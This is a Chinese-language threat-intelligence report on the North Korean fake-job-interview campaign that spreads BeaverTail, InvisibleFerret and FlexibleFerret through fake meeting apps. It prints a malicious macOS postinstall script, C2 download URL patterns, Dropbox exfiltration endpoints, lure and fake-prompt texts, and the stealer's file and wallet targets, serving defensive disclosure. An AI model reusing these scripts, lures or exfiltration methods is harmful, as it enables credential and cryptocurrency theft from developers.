# [APT] FlexibleFerret与BeaverTail朝鲜假面试报错诱装macOS视频与更新窃密

* **攻击类型**：APT 定向鱼叉社工与跨平台恶意软件投递（朝鲜“Contagious Interview”行动：假招聘面试/开源协作引流 + 视频会议故障报错诱装恶意 DMG/PKG/MSI + 假登录窗/假 Gatekeeper 损坏弹窗掩护 + 跨平台加密货币钱包与开发者凭据窃密）
* **活跃时间与地区**：2023 年 11 月至 2025 年 12 月持续活跃（Unit 42 于 2023 年 11 月首次披露、2024 年 10 月 9 日披露 Qt 跨平台变体；SentinelOne 于 2025 年 2 月 3 日披露 FlexibleFerret 变体，Apple 于 2025 年 1 月底推送 XProtect 5286 签名；本地捕获实样覆盖 2023-12-22 至 2025-12-10） · 全球范围（重点针对科技行业求职者、软件开发者及区块链/Web3/DeFi 工程师，借员工个人或办公设备进一步威胁其就职企业） · 关键定量指标：Qt 版 BeaverTail 定向窃取 **13** 种浏览器加密货币钱包扩展（较早期 JavaScript 版的 9 种新增 5 种、移除 1 种）；FlexibleFerret 核心组件 `InstallerAlert` 与早期 `ChromeUpdate` 二进制代码相似度达 **86%**
* **涉事软件与样本**：
  * **归因组织与行动**：朝鲜（DPRK）威胁行为体 / `CL-STA-0240`（`CL-STA-240`）/ `Contagious Interview` 行动（部分样本在 MalwareBazaar 标注为 `Lazarus`）
  * **恶意家族**：`BeaverTail`（JavaScript 版与 Qt 跨平台下载器/窃密器）、`InvisibleFerret`（Python 多模块后门与窃密器）、`Ferret` / `FlexibleFerret`（Apple XProtect 命名为 `FROSTYFERRET_UI`、`FRIENDLYFERRET_SECD`、`MULTI_FROSTYFERRET_CMDCODES`）
  * **伪装应用与投递载体**：`VCam`（`VCam_ARM64.zip`、`VCam_x86_64.zip`）、`CameraAccess`（`CameraAccess.zip`）、`MiroTalk`（`MiroTalk.dmg`、`MiroTalk.msi`）、`FreeConference`（`FreeConference.com` 假登录界面）、`Jami`（开源视频会议客户端仿冒体）、`MeetLab.dmg`、`ChromeUpdate`、`versus.pkg`（内含 `InstallerAlert.app`、`versus.app`、`AlertMsg`、`zoom`、`postinstall.sh`）、`ffmpeg.sh`、`com.apple.secd`、`logd`（`/private/var/tmp/logd`）、`arb_front_v2.zip`（仿 Arbitrum DeFi 前端项目）
  * **签名证书与 Bundle ID（FlexibleFerret）**：开发者签名姓名 `Liseth Alejandra Trujillo Garcia`；Team Identifier `58CD8AD5Z4`；Developer Identifier `VFYPGAKSLY`（后被吊销）；Bundle IDs：`Mac-Installer.AlertMsg`、`Mac-Installer.InstallerAlert`
  * **C2 与外传基础设施**：C2 IP `95.164.17[.]24`（端口 `1224`，URL 模式 `hxxp://<c2_server>:1224/pdown`、`hxxp://<c2_server>:1224/client/<campaign_id>`）、`185.235.241[.]208`；FlexibleFerret C2 域名 `zoom.callservice[.]us`；公网 IP 探测与云盘外传接口 `https://api.ipify.org`、`https://api.dropboxapi.com/oauth2/token`、`https://content.dropboxapi.com/2/files/upload`、`ip-api[.]com/json`
  * **关键样本哈希与本地样本总库路径**：
    * FlexibleFerret（SHA-1）：`versus.pkg`（`388ac48764927fa353328104d5a32ad825af51ce`）、`zoom`（`ee7a557347a10f74696dc19512ccc5fcfca77bc5`）、`Mac-Installer.AlertMsg`（`b071fbd9c42ff660e3f240e1921533e40f0067eb`）、`InstallerAlert`（`1a28013e4343fddf13e5c721f91970e942073b88`、`3e16c6489bac4ac2d76c555eb1c263cd7e92c9a5`、`76e3cb7be778f22d207623ce1907c1659f2c8215`、`b0caf49884d68f72d2a62aa32d5edf0e79fd9de1`、`bd73a1c03c24a8cdd744d8a513ae8d2ddfa2de5f`、`ccac0f0ba463c414b26ba67b5a3ddaabdef6d371`、`d8245cdf6f51216f29a71f25e70de827186bdf71`）、`VCam_ARM64.zip`（`203f7cfbf22b30408591e6148f5978350676268b`）、`CameraAccess.zip`（`a25dff88aeeaaf9f956446151a9d786495e2c546`）、`VCam_x86_64.zip`（`aa172bdccb8c14f53c059c8433c539049b6c2cdd`）
    * Qt 版 BeaverTail（SHA-256）：macOS DMG `000b4a77b1905cabdb59d2b576f6da1b2ef55a0258004e4a9e290e9f41fb6923`、`9abf6b93eafb797a3556bea1fe8a3b7311d2864d5a9a3687fce84bc1ec4a428c`；macOS Mach-O `0f5f0a3ac843df675168f82021c24180ea22f764f87f82f9f77fe8f0ba0b7132`、`d801ad1beeab3500c65434da51326d7648a3c54923d794b2411b7b6a2960f31e`；Windows MSI `36cac29ff3c503c2123514ea903836d5ad81067508a8e16f7947e3e675a08670`、`de6f9e9e2ce58a604fe22a9d42144191cfc90b4e0048dffcc69d696826ff7170`、`fd9e8fcc5bda88870b12b47cbb1cc8775ccff285f980c4a2b683463b26e36bf0`；Windows EXE `0621d37818c35e2557fdd8a729e50ea662ba518df8ca61a44cc3add5c6deb3cd`、`9e3a9dbf10793a27361b3cef4d2c87dbd3662646f4470e5242074df4cb96c6b4`、`d5c0b89e1dfbe9f5e5b2c3f745af895a36adf772f0b72a22052ae6dfa045cea6`
    * 本地样本总库路径：
      * `样本总库_All_Samples/05_APT与其他_APT_and_Other/macOS/malicious_samples/raw_archives/ContagiousInterview-MeetLab_230081198d15_230081198d15ae14d9eaae5339298a1879555b232732bbfd48418a38b8b65685.zip` 及 `payloads/ContagiousInterview-MeetLab_230081198d15ae14.dmg`（SHA-256 `230081198d15ae14d9eaae5339298a1879555b232732bbfd48418a38b8b65685`）
      * `样本总库_All_Samples/05_APT与其他_APT_and_Other/macOS/malicious_samples/raw_archives/BeaverTail_0f5f0a3ac843_BeaverTail.zip` 及 `payloads/BeaverTail_0f5f0a3ac843df67.bin`（SHA-256 `0f5f0a3ac843df675168f82021c24180ea22f764f87f82f9f77fe8f0ba0b7132`）
      * `样本总库_All_Samples/05_APT与其他_APT_and_Other/Cross-Platform/malicious_samples/raw_archives/InvisibleFerret-DPRK_10f86be3e564_InvisibleFerret.zip` 及 `payloads/InvisibleFerret-DPRK_10f86be3e564f2e4.py`（SHA-256 `10f86be3e564f2e463e45420eb5f9fbdb14f7427eac665cd9cc7901efbc4cc59`）
      * `样本总库_All_Samples/05_APT与其他_APT_and_Other/Cross-Platform/malicious_samples/raw_archives/Lazarus-BeaverTail_12c0f44a931b_12c0f44a931b9d0d74a2892565363bedfa13bec8e48ff5cd2352dec968f407ee.zip` 及 `payloads/Lazarus-BeaverTail_12c0f44a931b9d0d.zip`（SHA-256 `12c0f44a931b9d0d74a2892565363bedfa13bec8e48ff5cd2352dec968f407ee`）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：假招聘官社工接触与开源仓库广撒网引流

* **行为序列与强迫交互**：
  1. **LinkedIn / X 假招聘官定向物色**：朝鲜 `CL-STA-0240` 威胁行为体在 LinkedIn、X 等平台伪装成招聘方（如 2024 年 6 月至 8 月活跃的金融/Web3 领域假招聘官账号 `"Onder Kayabasi"` / `"Önder Kayabaşı"`），主动联系寻找区块链、Web3 与智能合约开发岗位的技术求职者。
  2. **在线技术面试与代码库诱饵**：攻击者向求职者发送在线面试邀约或视频会议链接，同时存在向 Web3/全栈工程师投递仿真前端工程压缩包（如仿 Arbitrum DeFi 前端的 `arb_front_v2.zip`，8,501,489 字节、内含 337 个工程文件）的编码面试剧本。
  3. **GitHub 真实仓库 Issue 广撒网（2024 年 12 月末起扩展）**：除定向求职面试外，SentinelLABS 观测到攻击者直接在合法开发者的 GitHub 仓库中开设虚假 Issue 并发表评论，附上伪装说明诱使开发者下载 `ffmpeg.sh` 等 Ferret 家族投递器。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术（SentinelOne 报告对面试链接报错诱骗流程的描述）】**
> * 攻击者通常要求目标通过特定链接与面试官沟通，该链接会抛出一条错误消息，并要求用户安装或更新虚拟会议所需的组件（如 `VCam` 或 `CameraAccess`）。（原文：`"Targets are typically asked to communicate with an interviewer through a link that throws an error message and a request to install or update some required piece of software such as VCam or CameraAccess for virtual meetings."`）
>
> **【原文转述话术（Unit 42 报告对 LinkedIn 假招聘官接触的描述）】**
> * 一名使用 `"Onder Kayabasi"` 身份的假招聘官通过 LinkedIn 联系目标，安排在线技术面试后，诱导目标在本地运行恶意代码（实际测试者于虚拟环境中运行后观测到程序回连 `95.164.17[.]24:1224`）。

#### 阶段 2：会议故障报错诱装恶意 DMG/PKG/MSI 与签名绕过

* **行为序列与强迫交互**：
  1. **会议软件故障借口**：受害者点击面试链接或按假招聘官指引加入视频会议时，遇到摄像头/音频组件缺失报错，或被要求使用特定视频会议客户端（如 `MiroTalk`、`FreeConference`、`Jami`、`MeetLab`）或 `ChromeUpdate` 更新包。
  2. **跨平台安装包投递（Qt 编译双端通吃）**：
     * **macOS 端（DMG / ZIP / PKG）**：投递 `MiroTalk.dmg`、`VCam_ARM64.zip`、`VCam_x86_64.zip`、`CameraAccess.zip`、仿冒 `Jami` 套件（`BeaverTail.zip` 含 `Jami`、`MiroTalk.dmg`、`downloader.py`、`readMe.txt`）、`MeetLab.dmg`（5,015,675 字节无公证 DMG，带 Finder 拖拽背景图及绕开 Apple 签名与公证流程的启动 bash 脚本）以及 Apple 安装包 `versus.pkg`。
     * **Windows 端（MSI）**：投递同名 `MiroTalk.msi` 等 Windows 安装包，由同一份 Qt 源码编译产出。
  3. **滥用合法开发者签名与无签名诱导**：FlexibleFerret 的 `InstallerAlert` 与 `versus.pkg` 组件使用了曾有效的 Apple 开发者签名（`Liseth Alejandra Trujillo Garcia`，Team ID `58CD8AD5Z4`，Dev ID `VFYPGAKSLY`）以规避早期基础拦截；在签名被吊销或使用无签名 `MeetLab.dmg`/`Jami` 时，则通过内嵌启动脚本或诱导用户手动放行绕过 Gatekeeper。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段浏览器错误弹窗的逐字界面截图文案（其核心要求均围绕安装 `VCam`、`CameraAccess`、`MiroTalk` 或 `FreeConference`）。

![阶段 2 实景（报告原图）：FlexibleFerret 投递包 versus.pkg 的内部解包结构，包含 InstallerAlert.app、versus.app（内含 AlertMsg 与 120.5 MiB resource4.png）及独立二进制 zoom](../assets/report_screenshots/p5_apt/www-sentinelone-com-4ed8565d26_1831fc47.png)

#### 阶段 3：前台假登录窗 / 假 Gatekeeper 损坏弹窗掩护与口令诱导

* **行为序列与强迫交互**：
  1. **BeaverTail 假会议登录窗掩护**：受害者安装并首次打开伪造的 `FreeConference` 或 `MiroTalk` 应用后，Qt 界面在前台显示逼真的登录窗口作为掩护，诱导用户停留在登录交互界面；与此同时，恶意逻辑在后台无声启动。
  2. **FlexibleFerret 假损坏提示麻痹用户**：`versus.pkg` 获取安装提权后，通过 `postinstall.sh` 将 `zoom`、`InstallerAlert.app` 与 `versus.app` 释放至 `/var/tmp/` 并记录日志到 `/private/tmp/postinstall.log`。脚本先在后台运行 `/var/tmp/zoom`，等待 2 秒后打开 `/var/tmp/InstallerAlert.app`，再拉起 `/tmp/versus.app` 弹出高仿 macOS Gatekeeper 的错误对话框，欺骗受害者以为程序因文件损坏未能运行。
  3. **部分无公证 DMG 的 `osascript` 假系统密码框（本地实样 `23008119` 实证）**：解包本地 5.02 MB macOS 窃密 DMG（内含 3 个 Rust 编译 Mach-O 及脚本）发现其调用 `osascript` 弹出密码输入框，并在安装过程中提示不要关闭窗口以获取用户开机口令。
* **真实诱骗原话 / 界面文案**：

> **【`versus.app` 仿冒 Gatekeeper 损坏提示原话（SentinelOne 逆向提取）】**
> * `"This file is damaged and cannot be opened"`（该文件已损坏，无法打开）
>
> **【Rust 窃密样本 `osascript` 密码提示相关字符串（本地实样 `23008119` 逆向提取）】**
> * `"Get pwd:"`（获取密码：）
> * `"Please don't close the window until the installation is complete"`（安装完成前请勿关闭窗口）

#### 阶段 4：后台持久化、13 类钱包与钥匙串窃取及 InvisibleFerret 远控收割

* **行为序列与强迫交互**：
  1. **FlexibleFerret 持久化与伪装系统进程**：
     * `/var/tmp/zoom` 联系伪造域名 `zoom.callservice[.]us`，并在 `~/Library/LaunchAgents/` 写入标签为 `com.zoom.plist` 的持久化代理（区别于正版 Zoom 的 `~/Library/LaunchAgents/us.zoom.ZoomDaemon.plist`），指向伪装系统日志服务的载荷 `/private/var/tmp/logd`。
     * 早期/关联变体还部署伪装为系统安全服务的后门 `com.apple.secd`（`FRIENDLYFERRET_SECD`）及 `ChromeUpdate` / `CameraAccess` 持久化代理，经 `https://api.ipify.org` 获取公网 IP 后，滥用 Dropbox API（`oauth2/token` 与 `2/files/upload`）回传窃取数据。
  2. **BeaverTail 窃密与拉取 Python 运行时**：
     * Qt 版 BeaverTail 窃取 macOS 浏览器密码、`login.keychain-db` 钥匙串及 Windows/macOS 上 Chrome 与 Microsoft Edge 中的 **13 种加密货币钱包扩展**数据，回传至 C2（如 `95.164.17[.]24:1224`、`185.235.241[.]208`）。
     * 随后请求 `hxxp://<c2_server>:1224/pdown` 下载 Python 环境（本地套件中的 `downloader.py` 在缺失 `requests` 库时自动执行 `pip install requests` 并落盘至 `~/.n2/pay`），再从 `hxxp://<c2_server>:1224/client/<campaign_id>` 下载一阶段 `InvisibleFerret`。
  3. **InvisibleFerret 多模块远控与文档收割**：
     * 部署初始下载器、主控后门与浏览器窃密器三大模块，收集宿主机指纹（含 `ip-api[.]com/json`）、记录键盘输入、窃取浏览器凭据与信用卡信息、按需下载 `AnyDesk` 实施图形远控，并通过 `ssh_env` / `ssh_upload`（`ss_ufind`）定向搜索窃取 `.env` 文件（Windows 搜索 `C:\` 至 `G:\` 排除 `node_modules`，macOS/Linux 搜索 `~` 排除 `node_modules`）以及包含 `password`、`account` 关键词的 `.xls`/`.xlsx`/`.doc`/`.docx`/`.rtf` 文档和 `electrum`/`metamask` 钱包数据。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段界面文案（全部动作均在后台静默完成）。

![阶段 4 实景（报告原图）：FlexibleFerret 关联 Mach-O 二进制（growth）触发 XProtect 与 YARA 规则（含 XProtect_MACOS_FRIENDLYFERRET_SECD、~/.zshenv 持久化与 /Users/Shared/ 路径）的逆向匹配输出](../assets/report_screenshots/p5_apt/www-sentinelone-com-4ed8565d26_2c9ea1d5.png)

---

### 真实样本静态逆向与代码对抗特征

* **FlexibleFerret `versus.pkg` 安装后脚本（`postinstall.sh`，SentinelOne 报告原文还原）**：
  ```bash
  #!/bin/bash
  # Log the start of the script
  echo "$(date): Running post-installation script..." >> /tmp/postinstall.log

  # Check if the zoom file exists and execute it
  if [ -f /var/tmp/zoom ]; then
  echo "$(date): Zoom file exists, executing..." >> /tmp/postinstall.log
  /var/tmp/zoom >> /tmp/postinstall.log 2>&1 &
  else
  echo "$(date): Zoom file not found" >> /tmp/postinstall.log
  fi

  # Wait for 2 seconds
  sleep 2

  # Open the InstallerAlert.app if it exists
  if [ -d "/var/tmp/InstallerAlert.app" ]; then
  echo "$(date): Opening InstallerAlert.app..." >> /tmp/postinstall.log
  open "/var/tmp/InstallerAlert.app" >> /tmp/postinstall.log 2>&1
  else
  echo "$(date): InstallerAlert.app not found" >> /tmp/postinstall.log
  fi

  # Wait for 2 seconds
  sleep 2

  # Log the end of the script
  echo "$(date): Post-installation script completed." >> /tmp/postinstall.log

  exit 0
  ```
* **FlexibleFerret Mach-O 硬编码外连与云盘外传特征（`__TEXT.__cstring`）**：
  ```text
  21  22   3.__TEXT.__cstring        ascii   https://api.ipify.org
  39  40   3.__TEXT.__cstring        ascii   https://api.dropboxapi.com/oauth2/token
  45  46   3.__TEXT.__cstring        ascii   https://content.dropboxapi.com/2/files/upload
  ```
* **Qt 版 BeaverTail 目标 13 种加密货币钱包扩展 ID 清单（Unit 42 统计）**：
  * Chrome 扩展：`nkbihfbeogaeaoehlefnkodbefgpgknn`（MetaMask Wallet）、`fhbohimaelbohpjbbldcngcnapndodjp`（BNB Chain Wallet）、`hnfanknocfeofbddgcijnmhnfnkdnaad`（Coinbase Wallet）、`ibnejdfjmmkpcnlpebklmnkoeoihofec`（TronLink Wallet）、`bfnaelmomeimhlpmgjnjophhpkkoljpa`（Phantom Wallet）、`aeachknmefphepccionboohckonoeemg`（Coin98 Wallet）、`hifafgmccdpekplomjjkcfgodnhcellj`（Crypto[.]com Wallet）、`jblndlipeogpafnldhgmapagcccfchpi`（Kaikas Wallet）、`acmacodkjbdgmoleebolmdjonilkdbch`（Rabby Wallet）、`dlcobpjiigpikoobohmabehhmhfoodbb`（Argent X - Starknet wallet）、`aholpfdialjgjfhomihkjbmgjidlcdno`（Exodus Web3 Wallet）。
  * Microsoft Edge 扩展：`ejbalbakoplchlghecdalmeeeajnimhm`（MetaMask Wallet）。
* **InvisibleFerret 跨版本指令演进（Unit 42 对比 Fake MiroTalk 与 Fake FreeConference 投放变体）**：
  * `ssh_cmd`：旧版检查参数是否为 `delete` 并回传 `[close]` 关闭会话；新版区分操作系统，Windows 下调用 `taskkill` 终止 `python.exe`，非 Windows 系统下调用 `killall` 终止 Python。
  * `ssh_env`：旧版仅采集 Windows `Documents`/`Downloads` 或类 Unix `/home`/`/Volumes` 文件上传至攻击者 FTP；新版在 Windows 下遍历 `C:\` 至 `G:\` 所有目录（忽略 `node_modules`），在其他系统下遍历 `~`（忽略 `node_modules`），定向搜刮 `.env` 环境配置与密钥文件。
  * `ss_ufind`（`ssh_upload` 子命令）：由 Python 全量枚举后过滤升级为直接调用 Windows `findstr` 或 macOS `find` 执行模式匹配。
* **本地实测样本核心静动态特征锚点**：
  * **`0f5f0a3a`（`BeaverTail.zip` 内 `Jami` 与 `downloader.py`）**：归档含 `BeaverTail/Jami`（770,832 字节 x86_64 Qt 无签名 Mach-O）、`BeaverTail/MiroTalk.dmg`、`BeaverTail/downloader.py` 与 `BeaverTail/readMe.txt`。`Jami` 二进制明文含 C2 `hxxp://95[.]164[.]17[.]24:1224` 及 `Google/Chrome/User Data`、`Application Support/BraveSoftware/Brave-Browser`、`/Library/Keychains/login[.]keychain-db`；`downloader.py` 硬编码 `host1 = 95[.]164[.]17[.]24`，将载荷写入 `~/.n2/pay` 并在缺少 `requests` 时自动执行 `pip install requests`。
  * **`10f86be3`（`InvisibleFerret.py`）**：25,561 字节明文 Python 源码（文件头 `\nimport `），含 `class System`、`sType="5346"`、`ip-api[.]com/json` 定位、以及 `['password','account','.xls','.xlsx','.doc','.docx','.rtf']` 关键词过滤与 `electrum`/`metamask` 窃取目标。
  * **`23008119`（无公证 macOS DMG `MeetLab.dmg`）**：5,015,675 字节 HFS+ DMG（解压后 9,562,112 字节），带背景图，捆绑 bash 脚本显式绕过 Apple 代码签名与公证流程；解包出 3 个双架构/未签名 Mach-O，导入 `_posix_spawnp`、`_sqlite3_open_v2`/`_sqlite3_prepare_v2`/`_sqlite3_column_text` 与 `_sysctlbyname`（`is_vm` 虚拟机探测），包含 `osascript-esrc/main[.]rs`（`"Opened ask window"` / `"Get pwd:"`）假密码弹窗逻辑，并针对 `/Library/Keychains/login[.]keychain-db`、`Chrome Safe Storage`、`/Library/Application Support/Telegram Desktop/tdata`、`/Applications/Ledger Live[.]app` 与 `Trezor` 采集数据至 `/Documents/temp_data/{Cards[.]txt,Wallets/,Keychain/}` 后压缩回传。
  * **`12c0f44a`（`arb_front_v2.zip`）**：8,501,489 字节 ZIP，包含 `arb_front_v2_done (1)/` 下 337 个成员（含 `package.json`、`.env`、`public/`、`src/actions/` 等完整 React/DeFi 前端工程结构，顶层组件包含连接钱包与提现界面文案，用作 Web3 工程师面试代码仓库诱饵）。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [SentinelOne: macOS FlexibleFerret DPRK Malware Variants](https://www.sentinelone.com/blog/macos-flexibleferret-further-variants-of-dprk-malware-family-unearthed)
  * [Unit 42: Contagious Interview BeaverTail & InvisibleFerret](https://unit42.paloaltonetworks.com/north-korean-threat-actors-lure-tech-job-seekers-as-fake-recruiters)
* **真实下载样本**：
  * `ContagiousInterview-MeetLab`（`MeetLab.dmg`）| SHA-256：`230081198d15ae14d9eaae5339298a1879555b232732bbfd48418a38b8b65685` | 来源：`MalwareBazaar` | 本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/macOS/malicious_samples/raw_archives/ContagiousInterview-MeetLab_230081198d15_230081198d15ae14d9eaae5339298a1879555b232732bbfd48418a38b8b65685.zip`；解包实体：`样本总库_All_Samples/05_APT与其他_APT_and_Other/macOS/malicious_samples/payloads/ContagiousInterview-MeetLab_230081198d15ae14.dmg`
  * `BeaverTail`（`Jami` / `BeaverTail.zip`）| SHA-256：`0f5f0a3ac843df675168f82021c24180ea22f764f87f82f9f77fe8f0ba0b7132` | 来源：`Objective-See` | 本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/macOS/malicious_samples/raw_archives/BeaverTail_0f5f0a3ac843_BeaverTail.zip`；解包实体：`样本总库_All_Samples/05_APT与其他_APT_and_Other/macOS/malicious_samples/payloads/BeaverTail_0f5f0a3ac843df67.bin`
  * `InvisibleFerret-DPRK`（`InvisibleFerret.py`）| SHA-256：`10f86be3e564f2e463e45420eb5f9fbdb14f7427eac665cd9cc7901efbc4cc59` | 来源：`Objective-See` | 本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Cross-Platform/malicious_samples/raw_archives/InvisibleFerret-DPRK_10f86be3e564_InvisibleFerret.zip`；解包实体：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Cross-Platform/malicious_samples/payloads/InvisibleFerret-DPRK_10f86be3e564f2e4.py`
  * `Lazarus-BeaverTail`（`arb_front_v2.zip`）| SHA-256：`12c0f44a931b9d0d74a2892565363bedfa13bec8e48ff5cd2352dec968f407ee` | 来源：`MalwareBazaar` | 本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Cross-Platform/malicious_samples/raw_archives/Lazarus-BeaverTail_12c0f44a931b_12c0f44a931b9d0d74a2892565363bedfa13bec8e48ff5cd2352dec968f407ee.zip`；解包实体：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Cross-Platform/malicious_samples/payloads/Lazarus-BeaverTail_12c0f44a931b9d0d.zip`
